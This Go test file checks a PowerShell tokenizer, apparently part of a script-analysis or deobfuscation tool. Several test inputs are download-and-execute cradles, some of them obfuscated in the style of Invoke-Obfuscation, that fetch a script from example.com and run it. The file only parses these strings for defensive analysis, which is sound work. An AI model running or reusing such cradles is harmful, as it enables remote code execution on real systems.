package ps

import (
	"reflect"
	"strings"
	"testing"
)

// significant drops whitespace, newlines and comments.
func significant(toks []Token) []Token {
	var out []Token
	for _, t := range toks {
		switch t.Kind {
		case Space, Newline, Comment:
		default:
			out = append(out, t)
		}
	}
	return out
}

func checkCovers(t *testing.T, src string, toks []Token) {
	t.Helper()
	if src == "" {
		if len(toks) != 0 {
			t.Errorf("Tokenize(%q) = %d tokens, want none", src, len(toks))
		}
		return
	}
	if len(toks) == 0 {
		t.Fatalf("Tokenize(%q) returned no tokens", src)
	}
	if toks[0].Pos != 0 {
		t.Errorf("Tokenize(%q): first Pos = %d, want 0", src, toks[0].Pos)
	}
	if end := toks[len(toks)-1].End; end != len(src) {
		t.Errorf("Tokenize(%q): last End = %d, want %d", src, end, len(src))
	}
	for i, tok := range toks {
		if tok.End <= tok.Pos {
			t.Errorf("Tokenize(%q): token %d %v is empty", src, i, tok)
		}
		if tok.Pos >= 0 && tok.End <= len(src) && tok.Pos <= tok.End && tok.Text != src[tok.Pos:tok.End] {
			t.Errorf("Tokenize(%q): token %d Text %q != src[%d:%d]", src, i, tok.Text, tok.Pos, tok.End)
		}
		if tok.Kind != ExpandString && tok.Parts != nil {
			t.Errorf("Tokenize(%q): %v token %d has Parts", src, tok.Kind, i)
		}
		var joined strings.Builder
		at := tok.Pos
		for _, p := range tok.Parts {
			if p.Pos < at || p.End <= p.Pos || p.End > tok.End {
				t.Errorf("Tokenize(%q): token %d part %+v out of order or outside [%d,%d)", src, i, p, at, tok.End)
				break
			}
			if p.Expr && p.Lit != src[p.Pos:p.End] {
				t.Errorf("Tokenize(%q): token %d expansion %+v is not its source text", src, i, p)
			}
			at = p.End
			joined.WriteString(p.Lit)
		}
		if tok.Kind == ExpandString && joined.String() != tok.Value {
			t.Errorf("Tokenize(%q): token %d Parts join to %q, Value is %q", src, i, joined.String(), tok.Value)
		}
		if i+1 < len(toks) && tok.End != toks[i+1].Pos {
			t.Errorf("Tokenize(%q): token %d ends at %d, token %d starts at %d", src, i, tok.End, i+1, toks[i+1].Pos)
		}
	}
}

func TestTokenizeCoversInput(t *testing.T) {
	inputs := []string{
		"",
		" ",
		"IEX (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1')",
		`.("{1}{0}"-f 'EX','I') (&("{0}{1}" -f 'New-Obj','ect') ("{1}{0}"-f'lient','Net.WebC')).Invoke()`,
		"& ( $ENV:COMSPec[4,24,25]-jOin'') ('a'+'b') |% { $_.Value }",
		"'abc",
		"\"abc",
		"\"a $(\"b",
		"\"$(\"$(\"$(",
		"@'\nnever closed",
		"@\"\nnever closed",
		"${unterminated",
		"<# block never closed",
		"# line comment\n$x = 1",
		"$x = 1 `\n  + 2",
		"\xff\xfe$a\xc0",
		"'bad \xff inside'",
		"$", "@", "`", "-", ".", ":", "[", "]", ")", "}", "@x",
		"[a[[a[[a[[a",
		"((((((((((",
		")))}}]]",
		"\x00\x01\x7f",
		"‘typographic’ + “quotes” – „more”",
		"$a.b`\n.c",
		"Write-Host a`nb `` c",
		"0x5A 1kb 1.5e3 1..5 42abc",
		"\r\n\r\n",
	}
	for _, src := range inputs {
		checkCovers(t, src, Tokenize(src))
	}
}

func TestStrings(t *testing.T) {
	tests := []struct {
		src   string
		kind  Kind
		value string
	}{
		{`'it''s'`, StringLit, "it's"},
		{"\"a`tb\"", ExpandString, "a\tb"},
		{`"say ""hi"""`, ExpandString, `say "hi"`},
		{"\"`0`a`b`e`f`n`r`t`v`q`\"\"", ExpandString, "\x00\a\be\f\n\r\t\vq\""},
		{"\"`u{263A}`u{1F600}\"", ExpandString, "☺\U0001F600"},
		{"\"`u{zz}\"", ExpandString, "u{zz}"},
		{"'a`tb'", StringLit, "a`tb"},
		{`"a $("b") c"`, ExpandString, `a $("b") c`},
		{`"a $(')') c"`, ExpandString, `a $(')') c`},
		{"@'\nline1\nline2\n'@", StringLit, "line1\nline2"},
		{"@'  \r\nx''y\r\n'@", StringLit, "x''y"},
		{"@'\n'@", StringLit, ""},
		{"@\"\nA`tB \"\"q\"\"\n\"@", ExpandString, "A\tB \"\"q\"\""},
		// Only the source line break before the closer is dropped, not a
		// decoded `r that happens to precede it.
		{"@\"\nabc`r\n\"@", ExpandString, "abc\r"},
		{"@\"\r\nabc\r\n\"@", ExpandString, "abc"},
		{"@\"\nabc`n\r\n\"@", ExpandString, "abc\n"},
		{"‘it’’s’", StringLit, "it’s"},
		{"“a””b”", ExpandString, "a”b"},
		{"'mixed\"'", StringLit, "mixed\""},
	}
	for _, tt := range tests {
		toks := Tokenize(tt.src)
		checkCovers(t, tt.src, toks)
		if len(toks) != 1 {
			t.Errorf("Tokenize(%q) = %v, want one token", tt.src, toks)
			continue
		}
		if toks[0].Kind != tt.kind || toks[0].Value != tt.value {
			t.Errorf("Tokenize(%q) = %v %q, want %v %q", tt.src, toks[0].Kind, toks[0].Value, tt.kind, tt.value)
		}
	}

	for _, src := range []string{"'abc", "\"abc", "\"abc`", "\"a $('b'", "@'\nabc", "@\"\nabc\n", "'bad \xff inside'"} {
		toks := Tokenize(src)
		checkCovers(t, src, toks)
		if len(toks) != 1 || toks[0].Kind != Opaque {
			t.Errorf("Tokenize(%q) = %v, want one Opaque token", src, toks)
		}
	}
}

func TestExpandParts(t *testing.T) {
	tests := []struct {
		src   string
		parts []Part
	}{
		{"\"a$x`$y$(1+1)b\"", []Part{
			{Lit: "a", Pos: 1, End: 2},
			{Lit: "$x", Expr: true, Pos: 2, End: 4},
			{Lit: "$y", Pos: 4, End: 7},
			{Lit: "$(1+1)", Expr: true, Pos: 7, End: 13},
			{Lit: "b", Pos: 13, End: 14},
		}},
		{`"$env:ComSpec"`, []Part{{Lit: "$env:ComSpec", Expr: true, Pos: 1, End: 13}}},
		{`"plain"`, []Part{{Lit: "plain", Pos: 1, End: 6}}},
		{`"${a b}x"`, []Part{{Lit: "${a b}", Expr: true, Pos: 1, End: 7}, {Lit: "x", Pos: 7, End: 8}}},
		{`"a""b"`, []Part{{Lit: `a"b`, Pos: 1, End: 5}}},
		{`"a $ b $"`, []Part{{Lit: "a $ b $", Pos: 1, End: 8}}},
		{`"$x:"`, []Part{{Lit: "$x", Expr: true, Pos: 1, End: 3}, {Lit: ":", Pos: 3, End: 4}}},
		{`"$?"`, []Part{{Lit: "$?", Expr: true, Pos: 1, End: 3}}},
		{"\"a`tb\"", []Part{{Lit: "a\tb", Pos: 1, End: 5}}},
		{"@\"\nA$x B\n\"@", []Part{
			{Lit: "A", Pos: 3, End: 4},
			{Lit: "$x", Expr: true, Pos: 4, End: 6},
			{Lit: " B", Pos: 6, End: 8},
		}},
		{"@\"\n$x\n\"@", []Part{{Lit: "$x", Expr: true, Pos: 3, End: 5}}},
		{"@\"\nabc`r\r\n\"@", []Part{{Lit: "abc\r", Pos: 3, End: 8}}},
		{`""`, nil},
		{`'single $x'`, nil},
		{"@'\n$x\n'@", nil},
		{`"unterminated $x`, nil},
	}
	for _, tt := range tests {
		toks := Tokenize(tt.src)
		if len(toks) != 1 {
			t.Errorf("Tokenize(%q) = %v, want one token", tt.src, toks)
			continue
		}
		if !reflect.DeepEqual(toks[0].Parts, tt.parts) {
			t.Errorf("Tokenize(%q).Parts =\n %+v\nwant\n %+v", tt.src, toks[0].Parts, tt.parts)
		}
	}
	// Value is unchanged by Parts: expansions stay as source text.
	if v := Tokenize("\"a$x`$y$(1+1)b\"")[0].Value; v != "a$x$y$(1+1)b" {
		t.Errorf("Value = %q", v)
	}
}

func TestVariables(t *testing.T) {
	tests := []struct{ src, value string }{
		{"$a", "a"},
		{"${a b}", "a b"},
		{"${`c}", "c"},
		{"${a`tb}", "a\tb"},
		{"$a?b", "a?b"},
		{"$a?", "a?"},
		{"$a:b:c", "a:b:c"},
		{"${a`}b}", "a}b"},
		{"$env:ComSpec", "env:comspec"},
		{"${Env:ComSpec}", "env:comspec"},
		{"$global:x", "global:x"},
		{"$PsHomE", "pshome"},
		{"$_", "_"},
		{"$?", "?"},
		{"$$", "$"},
	}
	for _, tt := range tests {
		toks := Tokenize(tt.src)
		checkCovers(t, tt.src, toks)
		if len(toks) != 1 || toks[0].Kind != Variable || toks[0].Value != tt.value {
			t.Errorf("Tokenize(%q) = %v, want one Variable %q", tt.src, toks, tt.value)
		}
	}

	toks := significant(Tokenize("$ENV:COMSPec[4,24,25]"))
	if toks[0].Kind != Variable || toks[0].Value != "env:comspec" || toks[1].Text != "[" || toks[1].Kind != Punct {
		t.Errorf("indexed variable: %v", toks)
	}
	toks = significant(Tokenize("$x::Foo"))
	if toks[0].Kind != Variable || toks[0].Value != "x" || toks[1].Text != "::" {
		t.Errorf("$x::Foo: %v", toks)
	}
}

func TestOperatorsAnyCase(t *testing.T) {
	for _, op := range []string{"-f", "-F", "-REPLACE", "-creplace", "-iReplace", "-split", "-join", "-bxor", "-eq"} {
		for _, src := range []string{"'a' " + op + " 'b'", "$x" + op + "'b'", "('a')" + op + "$y"} {
			var got *Token
			for _, tok := range Tokenize(src) {
				if strings.EqualFold(tok.Text, op) {
					got = &tok
					break
				}
			}
			want := strings.ToLower(strings.TrimPrefix(op, "-"))
			if got == nil || got.Kind != Operator || got.Value != want {
				t.Errorf("Tokenize(%q): %s = %v, want Operator %q", src, op, got, want)
			}
		}
	}

	params := []struct {
		src  string
		want []string // Values of Param tokens, in order
	}{
		{"Invoke-WebRequest -Uri 'http://example.com/'", []string{"uri"}},
		{"iwr -Uri http://example.com/ -OutFile x.ps1 -UseB", []string{"uri", "outfile", "useb"}},
		{"& $cmd -Uri x", []string{"uri"}},
		{"Write-Host (\"{0}\" -f 'a') -NoNewline", []string{"nonewline"}},
		{"powershell -NoP -Enc:abc", []string{"nop", "enc"}},
		{"Write-Host \"{0}\" -f 'a'", []string{"f"}},
	}
	for _, tt := range params {
		var got []string
		for _, tok := range Tokenize(tt.src) {
			if tok.Kind == Param {
				got = append(got, tok.Value)
			}
		}
		if strings.Join(got, ",") != strings.Join(tt.want, ",") {
			t.Errorf("Tokenize(%q) params = %v, want %v", tt.src, got, tt.want)
		}
	}

	// Unary operators at statement start, and the -f inside a command's
	// parenthesised argument, are operators.
	for _, src := range []string{"-join ('a','b')", "Write-Host (\"{0}\" -f 'a')", "$x = -split 'a b'"} {
		found := false
		for _, tok := range Tokenize(src) {
			if tok.Kind == Param {
				t.Errorf("Tokenize(%q): unexpected Param %v", src, tok)
			}
			if tok.Kind == Operator && (tok.Value == "join" || tok.Value == "f" || tok.Value == "split") {
				found = true
			}
		}
		if !found {
			t.Errorf("Tokenize(%q): operator not found", src)
		}
	}
}

func TestBackticksInWords(t *testing.T) {
	toks := Tokenize("`Inv`oke-Ex`pression")
	if len(toks) != 1 || toks[0].Kind != Word || toks[0].Value != "Invoke-Expression" {
		t.Errorf("command word: %v", toks)
	}
	toks = significant(Tokenize("$wc.Down`l`oadString('x')"))
	if toks[2].Kind != Word || toks[2].Value != "DownloadString" || toks[2].Text != "Down`l`oadString" {
		t.Errorf("member word: %v", toks)
	}
	toks = significant(Tokenize("IEX http://exa`mple.com/a.ps1"))
	if len(toks) != 2 || toks[1].Kind != Word || toks[1].Value != "http://example.com/a.ps1" {
		t.Errorf("argument word: %v", toks)
	}
}

func TestNumbers(t *testing.T) {
	for _, src := range []string{"0x5A", "0X5a", "42", "1kb", "1.5", "1e3", "10l", "0x10L", "7MB", ".5"} {
		toks := Tokenize(src)
		if len(toks) != 1 || toks[0].Kind != Number || toks[0].Value != src {
			t.Errorf("Tokenize(%q) = %v, want one Number", src, toks)
		}
	}
	toks := Tokenize("1..5")
	if len(toks) != 3 || toks[0].Kind != Number || toks[1].Kind != Operator || toks[1].Value != ".." || toks[2].Kind != Number {
		t.Errorf("range: %v", toks)
	}
	toks = significant(Tokenize("[char]39"))
	if len(toks) != 2 || toks[1].Kind != Number || toks[1].Value != "39" {
		t.Errorf("cast number: %v", toks)
	}
}

func TestTypes(t *testing.T) {
	tests := []struct{ src, value string }{
		{"[char]", "char"},
		{"[ChaR]", "ChaR"},
		{"[System.Text.Encoding]", "System.Text.Encoding"},
		{"[char[]]", "char[]"},
		{"[char[ ] ]", "char[ ] "},
		{"[ char [] ]", " char [] "},
		{"[\tchar\t]", "\tchar\t"},
		{"[System.Collections.Generic.List[string]]", "System.Collections.Generic.List[string]"},
	}
	for _, tt := range tests {
		toks := Tokenize(tt.src)
		if len(toks) != 1 || toks[0].Kind != Type || toks[0].Value != tt.value {
			t.Errorf("Tokenize(%q) = %v, want one Type %q", tt.src, toks, tt.value)
		}
	}

	for _, src := range []string{"$a[0]", "'abc'[0]", "(x)[0]", "$a.b[0]", "$a[0][1]"} {
		for _, tok := range Tokenize(src) {
			if tok.Kind == Type {
				t.Errorf("Tokenize(%q): index became Type %v", src, tok)
			}
			if tok.Text == "[" && tok.Kind != Punct {
				t.Errorf("Tokenize(%q): [ is %v, want Punct", src, tok.Kind)
			}
		}
	}

	toks := significant(Tokenize("[Convert]::FromBase64String($s)"))
	if toks[0].Kind != Type || toks[1].Text != "::" || toks[2].Kind != Word || toks[2].Value != "FromBase64String" {
		t.Errorf("static call: %v", toks)
	}
	toks = significant(Tokenize("[int][char]'a'"))
	if toks[0].Kind != Type || toks[1].Kind != Type || toks[1].Value != "char" {
		t.Errorf("cast chain: %v", toks)
	}
	toks = significant(Tokenize("[4,26,25]"))
	if toks[0].Kind != Punct || toks[0].Text != "[" {
		t.Errorf("array-looking bracket: %v", toks)
	}
}

// TestObfuscatedLine checks the kinds across a whole hand-written line in
// the style Invoke-Obfuscation produces.
func TestObfuscatedLine(t *testing.T) {
	src := `.("{1}{0}"-f 'EX','I') (&("{0}{1}"-f 'New-Obj','ect') Net.WebClient).("{0}{1}" -f 'Download','String').Invoke($u)|&( $PsHomE[4]+$PshoME[34]+'X')`
	var got []string
	for _, tok := range significant(Tokenize(src)) {
		got = append(got, tok.Kind.String()+":"+tok.Value)
	}
	want := []string{
		"Punct:.", "Punct:(", `ExpandString:{1}{0}`, "Operator:f", "StringLit:EX", "Punct:,", "StringLit:I", "Punct:)",
		"Punct:(", "Punct:&", "Punct:(", `ExpandString:{0}{1}`, "Operator:f", "StringLit:New-Obj", "Punct:,", "StringLit:ect", "Punct:)",
		"Word:Net.WebClient", "Punct:)",
		"Punct:.", "Punct:(", `ExpandString:{0}{1}`, "Operator:f", "StringLit:Download", "Punct:,", "StringLit:String", "Punct:)",
		"Punct:.", "Word:Invoke", "Punct:(", "Variable:u", "Punct:)",
		"Punct:|", "Punct:&", "Punct:(", "Variable:pshome", "Punct:[", "Number:4", "Punct:]", "Operator:+",
		"Variable:pshome", "Punct:[", "Number:34", "Punct:]", "Operator:+", "StringLit:X", "Punct:)",
	}
	if strings.Join(got, " ") != strings.Join(want, " ") {
		t.Errorf("kinds:\n got %v\nwant %v", got, want)
	}
}

// TestWordKeepsBracket: no command can stand inside an index, so a word there
// runs over the "]" as it does anywhere else. PowerShell reports the index as
// unclosed.
func TestWordKeepsBracket(t *testing.T) {
	var got []string
	for _, tok := range significant(Tokenize("$a[$b | foo] -f 'x'")) {
		got = append(got, tok.Kind.String()+":"+tok.Value)
	}
	want := "Variable:a Punct:[ Variable:b Punct:| Word:foo] Param:f StringLit:x"
	if strings.Join(got, " ") != want {
		t.Errorf("kinds = %v, want %s", got, want)
	}

	toks := significant(Tokenize("foo a]b"))
	if len(toks) != 2 || toks[1].Kind != Word || toks[1].Value != "a]b" {
		t.Errorf("bare argument: %v", toks)
	}
}

func TestTrivia(t *testing.T) {
	src := "<# c #>$a # x\r\nfoo `\n -Bar"
	var got []string
	for _, tok := range Tokenize(src) {
		got = append(got, tok.Kind.String())
	}
	// The line continuation keeps foo's argument mode, so -Bar is a Param.
	want := "Comment Variable Space Comment Newline Word Space Param"
	if strings.Join(got, " ") != want {
		t.Errorf("kinds = %v, want %s", got, want)
	}
}

// PowerShell's whitespace is every Unicode separator (Zs, Zl, Zp), but
// only \r and \n end a line.
func TestUnicodeSeparators(t *testing.T) {
	for _, sp := range []string{" ", "\u00a0", "\u0085", "\u2003", "\u3000", "\u2028", "\u2029"} {
		var got []string
		for _, tk := range Tokenize("cmd" + sp + "-ov" + sp + "x") {
			got = append(got, tk.Kind.String()+":"+tk.Value)
		}
		if g, want := strings.Join(got, "|"), "Word:cmd|Space:"+sp+"|Param:ov|Space:"+sp+"|Word:x"; g != want {
			t.Errorf("%q: %q, want %q", sp, g, want)
		}
		// Any whitespace may follow a here-string's opening quote.
		for _, q := range []string{"'", "\""} {
			toks := Tokenize("@" + q + sp + "\na\n" + q + "@\nb")
			if len(toks) != 3 || toks[0].Value != "a" || toks[1].Kind != Newline || toks[2].Value != "b" {
				t.Errorf("here-string @%s%q: %v", q, sp, toks)
			}
		}
	}
	// A separator is not the newline a here-string needs.
	if toks := Tokenize("@'\u2028a\n'@"); toks[0].Kind == StringLit && toks[0].Value == "a" {
		t.Errorf("U+2028 opened a here-string: %v", toks)
	}
}

func FuzzTokenize(f *testing.F) {
	addBenchSamples(f)
	for _, s := range []string{
		"IEX (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1')",
		"\"a $(\"b $('c')\") `u{41}\"", "@'\nx\n'@", "@\"\n$x`r\n\"@", "$a[$b | foo]", "[char[]]$a[0]", "${a`}b}", "\xff'",
	} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, src string) {
		checkCovers(t, src, Tokenize(src))
	})
}

// TestCommandsNamedByOddTokens: the first word of a command is its name even
// if it looks like a parameter or a redirection, and --% after it is what it
// is after any name. A type in a break's label takes no index.
func TestCommandsNamedByOddTokens(t *testing.T) {
	for src, want := range map[string]string{
		"-foo:--% b;c":         "b;c",
		"$a=-foo: --% b;c":     "b;c",
		"& -foo:--% b;c":       "b;c",
		"&<--% <#k#> b;c":      "<#k#> b;c",
		"& 2>--% b;c":          "b;c",
		"break [ a ]?[0]#c":    "?[0]#c",
		"a -foo:--% 'b'":       "'b'",
		"& a >--% 'b'":         "'b'",
		"break [ a ]'x'?[0]#c": "#c",
		"break $a.1.(1)b#c":    "b#c", // a number may name a member and be called
		"break $a.1(2)b#c":     "b#c",
		"break $a.1.{1}b#c":    "b#c",
	} {
		toks := significant(Tokenize(src))
		if last := toks[len(toks)-1]; strings.TrimSpace(last.Text) != want && !(want == "#c" && last.Text == "]") {
			t.Errorf("%q ends in %q, want %q", src, last.Text, want)
		}
	}
}

// A script has at most maxTokens tokens: a list of numbers has one for each
// byte, and a token takes some ninety.
func TestTokenizeBound(t *testing.T) {
	src := "$x='a'+'b'; " + strings.Repeat("1,", maxTokens/2) + "1; iex 'ls'"
	toks := Tokenize(src)
	last := toks[len(toks)-1]
	if len(toks) != maxTokens+1 || last.Kind != Opaque || last.End != len(src) || last.Text != src[last.Pos:] || last.Pos != toks[maxTokens-1].End {
		t.Errorf("%d tokens, the last is %v from %d to %d", len(toks), last.Kind, last.Pos, last.End)
	}
	if f := FoldScript(src, DefaultBudget()); f.Out != "$x='ab'"+src[len("$x='a'+'b'"):] || len(f.Sinks) != 0 {
		t.Errorf("got %.40q, %d sinks", f.Out, len(f.Sinks))
	}
}
